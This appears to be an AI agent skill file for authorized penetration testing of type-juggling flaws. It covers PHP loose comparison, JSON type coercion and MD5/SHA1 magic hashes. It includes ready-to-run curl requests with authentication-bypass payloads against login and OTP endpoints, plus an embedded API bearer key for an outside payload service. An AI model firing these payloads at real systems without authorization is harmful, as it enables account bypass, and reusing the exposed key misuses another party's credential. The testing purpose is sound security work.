---
name: type-juggling
description: "Exploit loose type comparison and coercion bugs in authentication, authorization, and business logic — PHP loose comparison, JSON type confusion, and magic hash collisions."
---

## When to use

Use after loading the owning family playbook: [authentication, session, and OAuth family](../../auth-session-oauth/SKILL.md).
Apply when the backend uses PHP, Node.js, or any language with loose comparison operators.
Use when authentication checks compare user input to stored hashes or tokens.
Target login, password reset, OTP verification, and API key validation endpoints.
Watch for JSON APIs that accept mixed types (string vs integer vs boolean vs null).
Do not use where strict comparison is confirmed from source or behavior.

## Inputs

- Authorization record naming target, environment, accounts, and test window.
- Identified backend language and framework (PHP, Node.js, Python, Ruby).
- Login, OTP, and token verification endpoints.
- Known hash algorithms in use (MD5, SHA1, bcrypt).
- Baseline request and response for valid and invalid credentials.
- An owned account for authenticated tests.
- Evidence storage with redaction rules.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world type juggling techniques and magic hashes:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"Type Juggling","limit":5}'
```

Search for type confusion bypass reports:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_bypasses" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"protection":"login","topic":"type juggling","limit":5}'
```

## Procedure

1. **Identify comparison endpoints.** Focus on login, OTP, token check, and password reset verify.
2. **Test integer coercion in JSON.** Send `{"password":0}` instead of a string — in PHP `0 == "any_string"` is true.
3. **Test boolean coercion.** Send `{"password":true}` — in some languages `true == "any_string"`.
4. **Test null coercion.** Send `{"password":null}` — may bypass empty-string or missing checks.
5. **Test empty array.** Send `{"password":[]}` — may coerce to falsy or cause type error leaking info.
6. **Test magic hash — MD5 0e prefix.** Use password `240610708` whose MD5 is `0e462097431906509019562988736854`. If compared with `==`, this equals `0` (scientific notation).
7. **Test magic hash — additional values.** Try `QNKCDZO` (MD5: `0e830400451993494058024219903391`), `aabg7XSs` (MD5: `0e087386482136013740957780965295`).
8. **Test SHA1 magic hashes.** Try `aaroZmOk` (SHA1: `0e00000000000000000000000000000000000000`) if SHA1 is used.
9. **Test string-to-integer.** Send `{"otp":"0"}` or `{"otp":0}` for OTP verification.
10. **Test array parameter.** Send `password[]=` in URL-encoded form to trigger array comparison.
11. **Test loose comparison in authorization.** Send `{"role":1}` instead of `{"role":"admin"}` where `1 == true`.
12. **Compare baseline.** Ensure each probe is compared to a known-bad baseline response.
13. **Run negative control.** Confirm valid credentials still work normally.
14. **Trace the source.** Identify if the backend uses `==` vs `===` from behavior or error messages.
15. **Assess impact.** Determine if auth bypass, privilege escalation, or data access results.
16. **Stop at proof.** Do not use a bypassed account for further actions.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### Integer zero coercion — password bypass

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"username":"admin","password":0}' \
  "https://TARGET/api/login"
```

### Boolean true coercion — password bypass

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"username":"admin","password":true}' \
  "https://TARGET/api/login"
```

### Magic hash — MD5 0e collision (240610708)

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"240610708"}' \
  "https://TARGET/api/login"
```

### Magic hash — QNKCDZO

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"QNKCDZO"}' \
  "https://TARGET/api/login"
```

### OTP integer coercion

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -d '{"phone":"9843755767","otp":0}' \
  "https://TARGET/api/verify-otp"
```

### Array parameter — form-encoded

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/x-www-form-urlencoded" \
  -d 'username=admin&password[]=' \
  "https://TARGET/api/login"
```

## Evidence requirements

- Baseline response for wrong password (expected 401/403).
- Coerced input response showing auth bypass (200 or token returned).
- Negative control with correct credentials confirming normal flow.
- The specific coercion type (integer 0, boolean true, magic hash, null).
- Backend language evidence (PHP version, error messages, framework hints).

## Outputs and hand-off

Produce a finding note with:
- The vulnerable endpoint and parameter.
- The coercion type and exact payload that bypassed the check.
- Comparison of baseline (wrong password) vs coerced (bypass) responses.
- Impact assessment (auth bypass, privilege escalation, etc.).

Return to the owning [authentication, session, and OAuth family](../../auth-session-oauth/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md). Do not expand into account takeover or data exfiltration.

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger Web Security Academy: https://portswigger.net/web-security
- PHP Type Juggling: https://owasp.org/www-pdf-archive/PHPMagicTricks-TypeJuggling.pdf
- Magic Hashes: https://github.com/spaze/hashes
